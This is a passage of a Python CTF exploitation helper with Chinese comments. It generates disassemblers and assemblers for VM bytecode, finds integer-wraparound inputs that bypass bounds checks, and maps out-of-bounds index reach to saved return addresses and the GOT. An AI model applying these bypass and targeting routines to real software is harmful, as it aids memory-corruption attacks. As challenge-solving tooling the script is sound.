#!/usr/bin/env python3
"""pwn-vm-jit-interpreter 辅助脚本 —— VM 指令表脚手架 / 整数回绕边界求解 / OOB 可达范围 / RWX JIT 骨架（零第三方依赖）。

子命令：
  gen-disasm  指令表 → C switch 反汇编器（--lang c）或 Python 反汇编器（--lang py）；
              产物是完整可编译 / 可直接运行的文件（含 main + 参数解析），不是片段
  gen-asm     指令表 → pwntools 组装器（class Asm，一条指令一行）；无 pwntools 时自动退到 struct
  solve-wrap  mul/add/sub/shl/shr/cast 的 W 位回绕求解：给"最小越界输入" + 十进制/十六进制 +
              "为什么能绕过比较"一句话；--signed 只保留有符号视图为正的解
  oob         数组基址 + 元素宽度 + 索引类型 → 可达地址区间 + 目标偏移可达性表（含字节差/元素差）
  jit         mmap(PROT_READ|WRITE|EXEC) 写 shellcode 再跳转的 C / pwntools 骨架；
              --probe --maps 解析 /proc/*/maps 文本找 rwxp 段并给探测命令
  selftest    内存断言自检（不落盘、无随机、无时间戳）

示例：
  python3 helper.py gen-disasm --opcodes "PUSH:0x01:imm32;ADD:0x02:;LOAD:0x10:reg8,reg8" --lang c --out artifacts/vm_disasm.c
  python3 helper.py solve-wrap --op mul --factor 8 --width 64 --limit 0x1000 --json
  python3 helper.py oob --base 0x7fffffffe100 --elem-size 8 --index-type int32 --target "saved_rip=0x28" --json
"""
from __future__ import annotations

import argparse
import json
import os
import re
import sys

# ------------------------------------------------------------------ 常量表

# 操作数类型：kind → 人类叫法。位宽由 token 的数字后缀给（imm32 → 4 字节）。
KIND_NAMES = {
    "imm": "立即数",
    "reg": "寄存器号",
    "addr": "代码地址",
    "off": "内存偏移",
    "mem": "内存操作数",
    "flag": "标志位选择",
    "disp": "位移",
}
OP_TOKEN_RE = re.compile(r"^([a-z]+)(\d*)$")

# 生成的 pwntools 组装器里，方法名不能撞 Python 关键字
PY_RESERVED = {
    "and", "as", "assert", "async", "await", "break", "class", "continue", "def", "del",
    "elif", "else", "except", "finally", "for", "from", "global", "if", "import", "in",
    "is", "lambda", "nonlocal", "not", "or", "pass", "raise", "return", "try", "while",
    "with", "yield", "None", "True", "False", "self", "cls", "print", "input", "type",
}

PACK_FN = {1: "p8", 2: "p16", 4: "p32", 8: "p64"}
PACK_MASK = {1: "0xff", 2: "0xffff", 4: "0xffffffff", 8: "(1 << 64) - 1"}

INDEX_TYPES = {
    "int8": (8, True), "int16": (16, True), "int32": (32, True), "int64": (64, True),
    "uint8": (8, False), "uint16": (16, False), "uint32": (32, False), "uint64": (64, False),
    "size_t": (64, False), "ssize_t": (64, True),
}

MAX_LIMIT_ITERS = 1 << 22  # solve-wrap 的逐余数扫描上限；超过就劝用解析解

DEFAULT_SC_HEX = "6a01585fc3"  # push 1; pop rax; pop rdi; ret —— 只是"能跑完就返回"的探针

MAPS_RE = re.compile(
    r"^(?P<start>[0-9a-fA-F]+)-(?P<end>[0-9a-fA-F]+)\s+(?P<perms>\S{4})\s+"
    r"(?P<off>[0-9a-fA-F]+)\s+(?P<dev>\S+)\s+(?P<inode>\d+)\s*(?P<path>.*)$"
)


class HelperError(Exception):
    """带中文 message 的失败；CLI 层统一转 rc=2（用法/文件错误）。"""


def load_text(path: str) -> str:
    """读文本；不存在/是目录/无权限 → HelperError（CLI 层出 stderr + rc2，不出 traceback）。"""
    real = localize_path(path)
    try:
        with open(real, "r", encoding="utf-8", errors="replace", newline="") as fh:
            return fh.read()
    except FileNotFoundError:
        raise HelperError("文件不存在: %s" % path)
    except IsADirectoryError:
        raise HelperError("这是目录不是文件: %s" % path)
    except PermissionError:
        raise HelperError("没有读权限: %s" % path)
    except OSError as exc:
        raise HelperError("读取失败: %s (%s)" % (path, exc))


def localize_path(path: str) -> str:
    """WSL 风格 /mnt/<盘符>/... 在 Windows 侧跑脚本时映射回盘符路径。"""
    m = re.match(r"^/mnt/([A-Za-z])/(.*)$", path or "")
    if m and os.name == "nt":
        return "%s:\\%s" % (m.group(1).upper(), m.group(2).replace("/", "\\"))
    return path


def parse_int(text, what="数值"):
    """'0x1f' / '31' / '31h' 都能吃；解析不了就报清楚是哪个参数。"""
    if isinstance(text, int):
        return text
    s = str(text).strip().replace("_", "")
    if not s:
        raise HelperError("%s 是空串" % what)
    try:
        if s.lower().startswith("0x"):
            return int(s, 16)
        if s.lower().endswith("h"):
            return int(s[:-1], 16)
        return int(s, 10)
    except ValueError:
        raise HelperError("%s 无法解析为整数: %r（要 0x 十六进制或十进制）" % (what, text))


def write_text(path: str, text: str) -> None:
    parent = os.path.dirname(os.path.abspath(path))
    if parent and not os.path.isdir(parent):
        os.makedirs(parent, exist_ok=True)
    with open(path, "w", encoding="utf-8", newline="\n") as fh:
        fh.write(text)


def hx(v: int) -> str:
    return "0x%x" % v


def shx(v: int) -> str:
    """带符号的十六进制：负数写成 -0x...，别出 0x-400000000 这种看不出正负的串。"""
    return "-0x%x" % -v if v < 0 else "0x%x" % v


# ------------------------------------------------------------------ 指令表

def parse_operand_token(tok: str) -> dict:
    tok = (tok or "").strip().lower()
    m = OP_TOKEN_RE.match(tok)
    if not m:
        raise HelperError("操作数 token 无法解析: %r（形如 imm32 / reg8 / addr16 / off32）" % tok)
    kind, digits = m.group(1), m.group(2)
    if kind not in KIND_NAMES:
        raise HelperError("未知操作数类型 %r，可选: %s" % (kind, "/".join(sorted(KIND_NAMES))))
    bits = int(digits) if digits else 8
    if bits not in (8, 16, 32, 64):
        raise HelperError("操作数位宽只支持 8/16/32/64，收到 %d（token %r）" % (bits, tok))
    return {"kind": kind, "bits": bits, "bytes": bits // 8, "token": tok}


def parse_layout(layout: str) -> list:
    if not layout or not layout.strip():
        return []
    return [parse_operand_token(t) for t in layout.split(",") if t.strip()]


def make_entry(name: str, opcode: int, layout: str, comment: str = "") -> dict:
    name = (name or "").strip()
    if not name:
        raise HelperError("操作码缺名字（写成 NAME:opcode:layout）")
    if not re.match(r"^[A-Za-z_][A-Za-z0-9_.]*$", name):
        raise HelperError("操作码名字只允许字母/数字/下划线/点: %r" % name)
    if not 0 <= opcode <= 0xFF:
        raise HelperError("opcode 必须在 0x00-0xff，收到 %s（跳表按 1 字节下标取值）" % hx(opcode))
    ops = parse_layout(layout)
    mnemonic = name.lower().replace(".", "_")
    method = mnemonic if mnemonic not in PY_RESERVED and not mnemonic[0].isdigit() else "op_" + mnemonic
    return {
        "name": name,
        "mnemonic": mnemonic,
        "method": method,
        "opcode": opcode,
        "operands": ops,
        "size": 1 + sum(o["bytes"] for o in ops),
        "layout": ",".join(o["token"] for o in ops),
        "comment": comment or "",
    }


def parse_opcodes_cli(text: str) -> list:
    """NAME:opcode:operand_layout，条目用 ; 或换行分隔（布局里的逗号不会被误切）。"""
    entries, seen = [], {}
    for item in re.split(r"[;\n]+", text or ""):
        item = item.strip()
        if not item or item.startswith("#"):
            continue
        parts = item.split(":", 2)
        if len(parts) < 2:
            raise HelperError("条目格式应为 NAME:opcode[:layout]，收到 %r" % item)
        ent = make_entry(parts[0], parse_int(parts[1], "opcode %r 的 opcode" % parts[0]),
                         parts[2] if len(parts) > 2 else "")
        if ent["opcode"] in seen:
            raise HelperError("opcode %s 重复（%s 与 %s）：跳表下标撞车，表就错了"
                              % (hx(ent["opcode"]), seen[ent["opcode"]], ent["name"]))
        seen[ent["opcode"]] = ent["name"]
        entries.append(ent)
    if not entries:
        raise HelperError("没解析到任何 opcode：--opcodes 要给至少一条 NAME:opcode:layout")
    return sorted(entries, key=lambda e: e["opcode"])


def entries_from_spec(path: str) -> list:
    """吃两种 --spec 形态：{"opcodes":[{name,opcode,layout}]} 与 {"opcodes":{"0x01":{mnemonic,operands}}}。"""
    raw = load_text(path)
    try:
        spec = json.loads(raw)
    except json.JSONDecodeError as exc:
        raise HelperError("--spec 不是合法 JSON: %s (%s)" % (path, exc))
    if not isinstance(spec, dict):
        raise HelperError("--spec 顶层必须是对象: %s" % path)
    node = spec.get("opcodes")
    entries, seen = [], {}
    if isinstance(node, dict):
        for key, val in node.items():
            if not isinstance(val, dict):
                raise HelperError("--spec.opcodes[%r] 必须是对象" % key)
            layout = val.get("layout")
            if layout is None:
                layout = ",".join(str(x) for x in (val.get("operands") or []))
            ent = make_entry(val.get("name") or val.get("mnemonic") or "", parse_int(key, "opcode 键 %r" % key),
                             layout, str(val.get("comment") or ""))
            entries.append(ent)
    elif isinstance(node, list):
        for item in node:
            if not isinstance(item, dict):
                raise HelperError("--spec.opcodes 列表项必须是对象")
            layout = item.get("layout")
            if layout is None:
                layout = ",".join(str(x) for x in (item.get("operands") or []))
            entries.append(make_entry(item.get("name") or item.get("mnemonic") or "",
                                      parse_int(item.get("opcode"), "条目 opcode"),
                                      layout, str(item.get("comment") or "")))
    else:
        raise HelperError("--spec 里没有 opcodes 数组/对象")
    for ent in entries:
        if ent["opcode"] in seen:
            raise HelperError("--spec 里 opcode %s 重复（%s 与 %s）"
                              % (hx(ent["opcode"]), seen[ent["opcode"]], ent["name"]))
        seen[ent["opcode"]] = ent["name"]
    if not entries:
        raise HelperError("--spec.opcodes 是空的")
    return sorted(entries, key=lambda e: e["opcode"])


# ------------------------------------------------------------------ 生成：C 反汇编器

C_TMPL = '''/* vm_disasm.c — 由 helper.py gen-disasm 生成（%COUNT% 个 opcode，端序 %ENDIAN%）
 *
 * 编译: gcc -O0 -g -o vm_disasm vm_disasm.c
 * 用法: ./vm_disasm bytecode.bin
 * 读法: 每行 `pc: opcode operands ; 人类可读`
 *       unknown > 0 = 指令表不全（多字节指令被按 1 字节 db 消费，后面全错位）
 */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>

#define ENDIAN_LE %LE%
#define OPCODE_COUNT %COUNT%u

static const unsigned char *g_bc;
static size_t g_len;
static size_t g_pc;

static uint64_t read_num(size_t off, unsigned bytes)
{
    uint64_t v = 0;
    unsigned i;
    for (i = 0; i < bytes; i++) {
#if ENDIAN_LE
        v |= (uint64_t)g_bc[g_pc + off + i] << (8u * i);
#else
        v = (v << 8) | (uint64_t)g_bc[g_pc + off + i];
#endif
    }
    return v;
}

static int truncated(size_t need)
{
    if (g_pc + need > g_len) {
        fprintf(stderr, "disasm: 指令截断 @pc=0x%zx 需要 %zu 字节, 只剩 %zu\\n",
                g_pc, need, g_len - g_pc);
        return 1;
    }
    return 0;
}

int main(int argc, char **argv)
{
    FILE *fp;
    long size;
    size_t cnt = 0, unknown = 0;

    if (argc < 2) {
        fprintf(stderr, "usage: %s bytecode.bin\\n", argv[0]);
        return 2;
    }
    fp = fopen(argv[1], "rb");
    if (fp == NULL) {
        perror(argv[1]);
        return 2;
    }
    if (fseek(fp, 0, SEEK_END) != 0) { fclose(fp); return 2; }
    size = ftell(fp);
    if (size <= 0) {
        fprintf(stderr, "%s: 空文件\\n", argv[1]);
        fclose(fp);
        return 2;
    }
    rewind(fp);
    g_bc = (const unsigned char *)malloc((size_t)size);
    if (g_bc == NULL) { fclose(fp); return 2; }
    if (fread((void *)g_bc, 1, (size_t)size, fp) != (size_t)size) {
        free((void *)g_bc);
        fclose(fp);
        return 2;
    }
    fclose(fp);
    g_len = (size_t)size;
    g_pc = 0;
    while (g_pc < g_len) {
        size_t at = g_pc;
        unsigned op = g_bc[g_pc++];
        cnt++;
        switch (op) {
%CASES%        default:
            printf("%04zx: %02x ; db 0x%02x <unknown>\\n", at, op, op);
            unknown++;
            break;
        }
    }
    fprintf(stderr, "disasm: %zu 字节 / %zu 条指令 / unknown=%zu\\n", g_len, cnt, unknown);
    free((void *)g_bc);
    return unknown ? 1 : 0;
}
'''


def _c_operand_comment(op: dict, idx: int) -> str:
    """注释里的可读形态；args 用 o[i] 占位，由调用方补参数。"""
    kind = op["kind"]
    if kind == "imm":
        width = op["bytes"] * 2
        return "#0x%0" + str(width) + "llx", "o[%d]" % idx
    if kind == "reg":
        return "r%llu", "o[%d]" % idx
    if kind == "addr":
        return "0x%04llx", "o[%d]" % idx
    if kind == "off":
        return "[+0x%llx]", "o[%d]" % idx
    if kind == "mem":
        return "*0x%llx", "o[%d]" % idx
    if kind == "flag":
        return "f%llu", "o[%d]" % idx
    return "0x%llx", "o[%d]" % idx


def _c_case(ent: dict) -> str:
    ops = ent["operands"]
    out = ["        case 0x%02x: { /* %s */\n" % (ent["opcode"], ent["name"].upper())]
    if ops:
        out.append("            unsigned long long o[%d];\n" % len(ops))
        total = sum(o["bytes"] for o in ops)
        out.append("            if (truncated(%du)) return 2;\n" % total)
        off = 0
        for i, op in enumerate(ops):
            out.append("            o[%d] = read_num(%du, %du);\n" % (i, off, op["bytes"]))
            off += op["bytes"]
        out.append("            g_pc += %du;\n" % total)
    # printf 格式串按"操作数十六进制 + 人类注释"两段拼，避免 Python 的 % 格式化吃掉 C 的 %
    fmt = "%04zx: %02x"
    args = ["at", "op"]
    for i, op in enumerate(ops):
        fmt += " %0" + str(op["bytes"] * 2) + "llx"
        args.append("o[%d]" % i)
    fmt += " ; " + ent["mnemonic"]
    for i, op in enumerate(ops):
        piece, arg = _c_operand_comment(op, i)
        fmt += (", " if i else " ") + piece
        args.append(arg)
    out.append('            printf("%s\\n", %s);\n' % (fmt, ", ".join(args)))
    out.append("            break;\n")
    out.append("        }\n")
    return "".join(out)


def build_c_disasm(entries: list, endian: str) -> str:
    cases = "".join(_c_case(e) for e in entries)
    text = (C_TMPL
            .replace("%COUNT%", str(len(entries)))
            .replace("%ENDIAN%", endian)
            .replace("%LE%", "1" if endian != "be" else "0")
            .replace("%CASES%", cases))
    return text


# ------------------------------------------------------------------ 生成：Python 反汇编器

PY_DISASM_TMPL = '''#!/usr/bin/env python3
"""vm_disasm.py — 由 helper.py gen-disasm 生成（%COUNT% 个 opcode，端序 %ENDIAN%）。

用法: python3 vm_disasm.py bytecode.bin [--json]
未知 opcode 按 1 字节消费并计入 unknown；unknown > 0 表示指令表不全。
"""
import json
import sys

ENDIAN = "%ENDIAN%"
OPCODES = {
%TABLE%
}


def disasm(blob):
    """字节码 → [(pc, opcode, mnemonic, [操作数值], 文本)]。"""
    rows, pc, unknown = [], 0, 0
    while pc < len(blob):
        at = pc
        op = blob[pc]
        pc += 1
        ent = OPCODES.get(op)
        if ent is None:
            rows.append((at, op, "db", [op], "db 0x%02x <unknown>" % op))
            unknown += 1
            continue
        name, operands = ent
        vals = []
        for kind, size in operands:
            if pc + size > len(blob):
                raise ValueError("指令截断 @pc=0x%x: %s 还需要 %d 字节" % (at, name, size))
            chunk = blob[pc:pc + size]
            vals.append(int.from_bytes(chunk, "little" if ENDIAN == "le" else "big"))
            pc += size
        head = "%04x: %02x " % (at, op) + " ".join(
            "%0*x" % (size * 2, v) for v, (kind, size) in zip(vals, operands))
        note = [name]
        for v, (kind, size) in zip(vals, operands):
            if kind == "reg":
                note.append("r%d" % v)
            elif kind in ("imm", "mem", "disp"):
                note.append("#0x%x" % v)
            elif kind == "off":
                note.append("[+0x%x]" % v)
            elif kind == "addr":
                note.append("0x%04x" % v)
            elif kind == "flag":
                note.append("f%d" % v)
            else:
                note.append("0x%x" % v)
        rows.append((at, op, name, vals, head + "; " + ", ".join(note)))
    return rows, unknown


def main(argv):
    if len(argv) < 2:
        print("usage: %s bytecode.bin [--json]" % argv[0], file=sys.stderr)
        return 2
    with open(argv[1], "rb") as fh:
        blob = fh.read()
    rows, unknown = disasm(blob)
    if "--json" in argv[2:]:
        print(json.dumps([{"pc": pc, "opcode": op, "name": name, "ops": vals, "text": txt}
                          for pc, op, name, vals, txt in rows], ensure_ascii=False, indent=1))
    else:
        for row in rows:
            print(row[4])
        print("-- %d 字节 / %d 条 / unknown=%d" % (len(blob), len(rows), unknown),
              file=sys.stderr)
    return 1 if unknown else 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
'''


def _py_operand_table(ent: dict) -> str:
    if not ent["operands"]:
        return '    0x%02x: ("%s", ()),' % (ent["opcode"], ent["mnemonic"])
    # 每个元素都带尾逗号：单操作数时 ("imm", 4) 会是扁平的 2 元组，
    # 后面 `for kind, size in operands` 就会 unpack 到字符串的字符上，必须写成 (("imm", 4),)
    ops = "".join('("%s", %d), ' % (o["kind"], o["bytes"]) for o in ent["operands"])
    return '    0x%02x: ("%s", (%s)),' % (ent["opcode"], ent["mnemonic"], ops)


def build_py_disasm(entries: list, endian: str) -> str:
    table = "\n".join(_py_operand_table(e) for e in entries)
    return (PY_DISASM_TMPL.replace("%COUNT%", str(len(entries)))
            .replace("%ENDIAN%", endian).replace("%TABLE%", table))


# ------------------------------------------------------------------ 生成：pwntools 组装器

ASM_TMPL = '''#!/usr/bin/env python3
"""vm_asm.py — 由 helper.py gen-asm 生成（%COUNT% 个 opcode）。

每条指令一行方法，链式调用:
    blob = Asm().push(0x41).load(0, 1).build()
没有 pwntools 时自动退到 struct，所以这份文件在裸 Python 上也能跑。
"""
import struct

try:
    from pwn import p8, p16, p32, p64
except ImportError:  # 裸环境：只要字节对，不依赖 pwntools
    p8 = lambda x: struct.pack("<B", x & 0xff)
    p16 = lambda x: struct.pack("<H", x & 0xffff)
    p32 = lambda x: struct.pack("<I", x & 0xffffffff)
    p64 = lambda x: struct.pack("<Q", x & ((1 << 64) - 1))


class Asm:
    """字节码组装器。opcode 表来源: helper.py gen-asm 的 --opcodes。"""

    def __init__(self):
        self.buf = bytearray()

%METHODS%
    def raw(self, data):
        self.buf += bytes(data)
        return self

    def build(self):
        return bytes(self.buf)

    def emit(self, path):
        with open(path, "wb") as fh:
            fh.write(self.build())
        return len(self.buf)


%DEMO%
if __name__ == "__main__":
    import sys
    blob = Asm()%CHAIN%.build()
    sys.stdout.write(blob.hex() + "\\n")
    sys.stderr.write("%d 字节\\n" % len(blob))
'''


def _asm_method(ent: dict) -> str:
    ops = ent["operands"]
    params, parts = [], ['p8(0x%02x)' % ent["opcode"]]
    for i, op in enumerate(ops):
        pname = "%s%d" % (op["kind"], i)
        params.append(pname)
        parts.append("%s(%s & %s)" % (PACK_FN[op["bytes"]], pname, PACK_MASK[op["bytes"]]))
    sig = "self" + (", " + ", ".join(params) if params else "")
    doc = "%s  -> 0x%02x  [%s]" % (ent["mnemonic"], ent["opcode"], ent["layout"] or "无操作数")
    body = " + ".join(parts)
    return ("    def %s(%s):\n"
            '        """%s"""\n'
            "        self.buf += %s\n"
            "        return self\n\n") % (ent["method"], sig, doc, body)


def build_asm(entries: list) -> str:
    methods = "".join(_asm_method(e) for e in entries)
    # 演示行要同时覆盖"带操作数"和"无操作数"两种形态：优先挑第一条带操作数的
    first = next((e for e in entries if e["operands"]), entries[0])
    params = ["0x%x" % 0x41 if i == 0 else "0" for i in range(len(first["operands"]))]
    # 演示行：一条带操作数的 + 一条无操作数的，保证产物一跑就能看出字节布局
    demo_chain = ".%s(%s)" % (first["method"], ", ".join(params))
    plain = next((e for e in entries if not e["operands"]), None)
    if plain is not None and plain is not first:
        demo_chain += ".%s()" % plain["method"]
    demo = "# 自检: python3 vm_asm.py  应当打印 %s 的十六进制\n" "DEMO_CHAIN = %r\n\n" % (
        demo_chain.lstrip("."), demo_chain)
    return (ASM_TMPL.replace("%COUNT%", str(len(entries)))
            .replace("%METHODS%", methods).replace("%DEMO%", demo)
            .replace("%CHAIN%", demo_chain))


# ------------------------------------------------------------------ solve-wrap

def _signed_view(v: int, bits: int) -> int:
    v &= (1 << bits) - 1
    return v - (1 << bits) if v >> (bits - 1) else v


def _reason(op: str, factor: int, bits: int, x: int, res: int, wrapped: bool) -> str:
    m = 1 << bits
    if op == "mul":
        return ("%d 位无符号下 %d*%d = 0x%x，超过 2^%d=0x%x 后回绕成 0x%x；"
                "`if (x*%d < len)` 用回绕后的值比较，检查通过，真实乘法结果却指向越界地址"
                % (bits, x, factor, x * factor, bits, m, res, factor))
    if op == "add":
        return ("%d 位无符号下 0x%x+%d 越过 2^%d 回绕成 0x%x；"
                "`if (x+%d <= n)` 通过（结果很小），但真实和是 0x%x —— 索引按真实值决定落点"
                % (bits, x, factor, bits, res, factor, x + factor))
    if op == "sub":
        return ("%d 位无符号下 0x%x-%d 借位回绕成 0x%x；"
                "减法在无符号下永远\"合法\"，`if (x-%d < n)` 只是把你送进另一个 far 地址"
                % (bits, x, factor, res, factor))
    if op == "shl":
        return ("%d 位下 0x%x<<%d 恰好溢出到 2^%d，截断为 0x%x；"
                "移位溢出在 C 里是 UB，实际编译结果就是\"高位被丢弃\"，比较全部失真"
                % (bits, x, factor, bits, res))
    return "回绕结果 0x%x（wrapped=%s）" % (res, wrapped)


def solve_wrap(op: str, factor: int, bits: int, limit: int, signed_only: bool, to_bits: int = 64) -> dict:
    if bits not in (8, 16, 32, 64):
        raise HelperError("--width 只支持 8/16/32/64，收到 %d" % bits)
    M = 1 << bits
    if limit < 0:
        raise HelperError("--limit 不能为负: %d" % limit)
    if limit >= M:
        raise HelperError("--limit 必须小于 2^%d=0x%x（否则任何值都\"在范围内\"，没有绕过可言）"
                          % (bits, M))
    res = {"op": op, "factor": factor, "width": bits, "limit": limit, "limit_hex": hx(limit),
           "mask": hx(M - 1), "signed_only": bool(signed_only), "bypassable": False,
           "candidates": [], "x": None, "result": None, "reason": ""}

    if op == "mul":
        if factor <= 0:
            raise HelperError("--factor 必须 > 0（乘数）")
        g = factor & (-factor)  # factor 的 2 的幂因子
        if g & (g - 1):
            g = 1
        mod = M // g
        inv = pow((factor // g) % mod, -1, mod) if mod > 1 else 0
        best = None
        scanned = 0
        for r in range(0, min(limit, MAX_LIMIT_ITERS) + 1):
            scanned += 1
            if r % g:
                continue
            x = ((r // g) * inv) % mod
            if x == 0:
                x = mod
            if x * factor < M:  # 没真溢出：这是"本来就在范围内"，不算绕过
                continue
            if (x * factor) % M != r:
                continue
            if signed_only and not 0 < _signed_view(x, bits):
                continue
            if best is None or x < best[0]:
                best = (x, r)
        res["scanned"] = scanned
        if best is None:
            res["reason"] = ("在 [0, 0x%x] 里找不到既真溢出又落回范围的正整数乘数解；"
                             "把 --limit 调大或放宽 --signed" % limit)
            return res
        x, r = best
    elif op == "add":
        x = M - (factor % M) if factor % M else 0
        if x == 0:
            res["reason"] = "factor 是 2^%d 的倍数：加它在无符号下等于加 0，没有回绕可用" % bits
            res["scanned"] = 1
            return res
        r = (x + factor) % M
        if r > limit:
            res["scanned"] = 1
            res["reason"] = ("最小可溢出输入 x=0x%x 的回绕结果是 0x%x > limit=0x%x；"
                             "把 --limit 调到 ≥ 0x%x" % (x, r, limit, r))
            return res
        res["scanned"] = 1
    elif op == "sub":
        need = M - limit
        if factor < need:
            res["scanned"] = 1
            res["reason"] = ("减法要回绕到 ≤0x%x 需要减数 ≥ 0x%x，--factor=%d 不够" % (limit, need, factor))
            return res
        x, r = 0, (0 - factor) % M
        res["scanned"] = 1
    elif op == "shl":
        if not 0 <= factor < 64:
            raise HelperError("--factor 当移位数用，需 0..63，收到 %d" % factor)
        if factor >= bits:
            x, r = 1, 0
        else:
            x = 1 << (bits - factor)
            r = (x << factor) % M
        if r > limit:
            res["scanned"] = 1
            res["reason"] = "移位最小溢出输入 0x%x 的结果 0x%x > limit=0x%x" % (x, r, limit)
            return res
        res["scanned"] = 1
    elif op == "shr":
        res["scanned"] = 0
        res["reason"] = ("右移不放大也不改变符号位的数值宽度：无符号下 |x>>n| ≤ |x|，"
                         "不会产生回绕，比较永远不会被绕过（要绕过就看符号位：signed 右移是算术右移，"
                         "负数变成更大的负数，代码若再转 size_t 才炸）")
        return res
    elif op == "cast":
        return _solve_cast(bits, to_bits, limit, signed_only)
    else:
        raise HelperError("--op 只支持 mul/add/sub/shl/shr/cast，收到 %r" % op)

    wrapped = True
    res.update({"bypassable": True, "x": x, "x_hex": hx(x), "x_dec": x,
                "result": r, "result_hex": hx(r), "wrapped": wrapped,
                "x_signed_view": _signed_view(x, bits),
                "result_signed_view": _signed_view(r, bits)})
    res["reason"] = _reason(op, factor, bits, x, r, wrapped)
    res["candidates"] = [{"x": x, "x_hex": hx(x), "result": r, "result_hex": hx(r)}, ]
    # 顺带给出同余族的下几个解，方便爆破时按序试
    if op == "mul" and res["candidates"]:
        step = M // (factor & (-factor)) if (factor & (-factor)) else M
        nxt = []
        for k in (1, 2, 3):
            cand = x + k * step
            if cand < M:
                nxt.append({"x": cand, "x_hex": hx(cand),
                            "result": (cand * factor) % M, "result_hex": hx((cand * factor) % M)})
        res["candidates"].extend(nxt)
    return res


def _solve_cast(bits: int, to_bits: int, limit: int, signed_only: bool) -> dict:
    """(int)x / (size_t)x：负数符号扩展后变巨值，是所有 `if (n > limit) reject` 的通行证。"""
    if to_bits not in (16, 32, 64):
        raise HelperError("--to-bits 只支持 16/32/64，收到 %d" % to_bits)
    if to_bits < bits:
        raise HelperError("--to-bits(%d) 小于 --width(%d)：那是截断不是扩展，另算" % (to_bits, bits))
    mask_to = (1 << to_bits) - 1
    smin = -(1 << (bits - 1))
    cands = [0, 1, limit, limit + 1, -1, -limit, -limit - 1, (1 << (bits - 1)) - 1, smin]
    seen, table = set(), []
    for c in cands:
        if c in seen or not smin <= c < (1 << (bits - 1)):
            continue
        seen.add(c)
        table.append({"x_signed": c, "x_hex": hx(c & ((1 << bits) - 1)),
                      "cast_hex": hx(c & mask_to), "cast_dec": c & mask_to,
                      "passes_le_limit": (c & mask_to) <= limit})
    answer = None
    for c in range(-1, max(-limit - 2, -4096) - 1, -1):
        if not smin <= c:
            break
        if (c & mask_to) > limit:
            answer = c
            break
    res = {"op": "cast", "width": bits, "to_bits": to_bits, "limit": limit, "limit_hex": hx(limit),
           "scanned": len(table), "table": table, "bypassable": answer is not None,
           "signed_only": bool(signed_only), "candidates": []}
    if answer is None:
        res["reason"] = "该 limit 已经大到连符号扩展都压不住（limit ≥ 2^%d）" % to_bits
        return res
    cast = answer & mask_to
    res.update({"x": answer, "x_hex": hx(answer & ((1 << bits) - 1)), "x_dec": answer,
                "result": cast, "result_hex": hx(cast), "wrapped": True,
                "x_signed_view": answer, "result_signed_view": _signed_view(cast, to_bits)})
    res["reason"] = ("int%d 的 %d 经符号扩展转成 size_t 是 0x%x（十进制 %d），"
                     "任何 `if (n > 0x%x) reject` 的 signed 比较都会放行（%d < 0x%x），"
                     "而 memcpy/read 拿到的是那个巨值"
                     % (bits, answer, cast, cast, limit, answer, limit))
    res["candidates"] = [{"x_signed": answer, "x_hex": hx(answer & ((1 << bits) - 1)),
                          "result_hex": hx(cast)}]
    return res


# ------------------------------------------------------------------ oob

def _category(name: str) -> str:
    n = (name or "").lower()
    if re.search(r"rip|ret|retaddr|saved|lr|pc\b", n):
        return "saved return address"
    if re.search(r"vtable|func|fnptr|hook|ptr", n) or re.search(r"(^|_)fn($|_)", n):
        return "function pointer"
    if re.search(r"got|plt|reloc", n):
        return "GOT"
    if re.search(r"stack|sp|bp", n):
        return "stack slot"
    return "other"


def parse_targets(text: str) -> list:
    """支持 '0x28,0x1a0' 与 'saved_rip=0x28,got_puts=abs:0x404000' 混写。

    默认按"相对 base 的字节偏移"解释；绝对地址必须显式 abs: 前缀（或整条走 --target-abs），
    不做 0x404000 这种"看着像地址"的猜测 —— 猜错的代价是画布上多一条假的可达边。"""
    out = []
    if not text:
        return out
    for item in re.split(r"[,;\s]+", text.strip()):
        if not item:
            continue
        if "=" in item:
            name, val = item.split("=", 1)
            name = name.strip() or "t%d" % len(out)
            val = val.strip()
            absolute = val.lower().startswith("abs:")
            if absolute:
                val = val[4:]
            out.append({"name": name, "value": parse_int(val, "目标 %r" % name), "absolute": absolute})
        else:
            out.append({"name": "t%d" % len(out), "value": parse_int(item, "目标偏移"),
                        "absolute": False})
    return out


def oob_range(base: int, elem: int, index_type: str, targets: list, ptr_bits: int = 64,
              force_abs: bool = False) -> dict:
    if index_type not in INDEX_TYPES:
        raise HelperError("--index-type 只支持 %s，收到 %r"
                          % ("/".join(sorted(INDEX_TYPES)), index_type))
    if elem <= 0:
        raise HelperError("--elem-size 必须 > 0，收到 %d" % elem)
    bits, signed = INDEX_TYPES[index_type]
    imax = (1 << (bits - 1)) - 1 if signed else (1 << bits) - 1
    imin = -(1 << (bits - 1)) if signed else 0
    pmask = (1 << ptr_bits) - 1
    lo_addr = (base + imin * elem) & pmask
    hi_addr = (base + imax * elem) & pmask
    # 索引宽度不够覆盖 64 位地址空间时，lo/hi 才是"两个真实端点的地址"；
    # 一旦 delta 跨度 ≥ 地址空间，任何地址都能凑出来，报 lo/hi 只会误导。
    covers_all = (imax - imin + 1) * elem >= (1 << ptr_bits)
    res = {
        "base": hx(base), "elem_size": elem, "index_type": index_type, "index_bits": bits,
        "index_signed": signed, "index_min": imin, "index_max": imax, "ptr_bits": ptr_bits,
        "reach": {
            "min_delta": shx(imin * elem), "max_delta": shx(imax * elem),
            "lo_addr": hx(lo_addr), "hi_addr": hx(hi_addr),
            "span_bytes": imax * elem - imin * elem,
            "covers_all": covers_all,
            "note": "区间按 %d 位索引 × %d 字节元素算；地址回绕已按 2^%d 取模" % (bits, elem, ptr_bits),
        },
        "targets": [],
    }
    for t in targets:
        abs_flag = force_abs or t.get("absolute", False)
        delta = t["value"] - base if abs_flag else t["value"]
        row = {"name": t["name"], "category": _category(t["name"]),
               "target": hx(t["value"]), "mode": "absolute" if abs_flag else "relative",
               "delta": shx(delta),
               "delta_dec": delta}
        if delta % elem:
            row.update({"reachable": False,
                        "why": "偏移 %s 不是元素宽度 %d 的整数倍：单次索引踩不到，需要两步或字节级原语"
                               % (hx(delta), elem)})
        else:
            idx = delta // elem
            row["index"] = idx
            row["addr_if_index"] = hx((base + delta) & pmask)
            if imin <= idx <= imax:
                row.update({"reachable": True,
                            "why": "index=%d 在 [%d, %d] 内；写入落在 %s"
                                   % (idx, imin, imax, hx((base + delta) & pmask))})
            else:
                over = idx - imax if idx > imax else imin - idx
                row.update({"reachable": False,
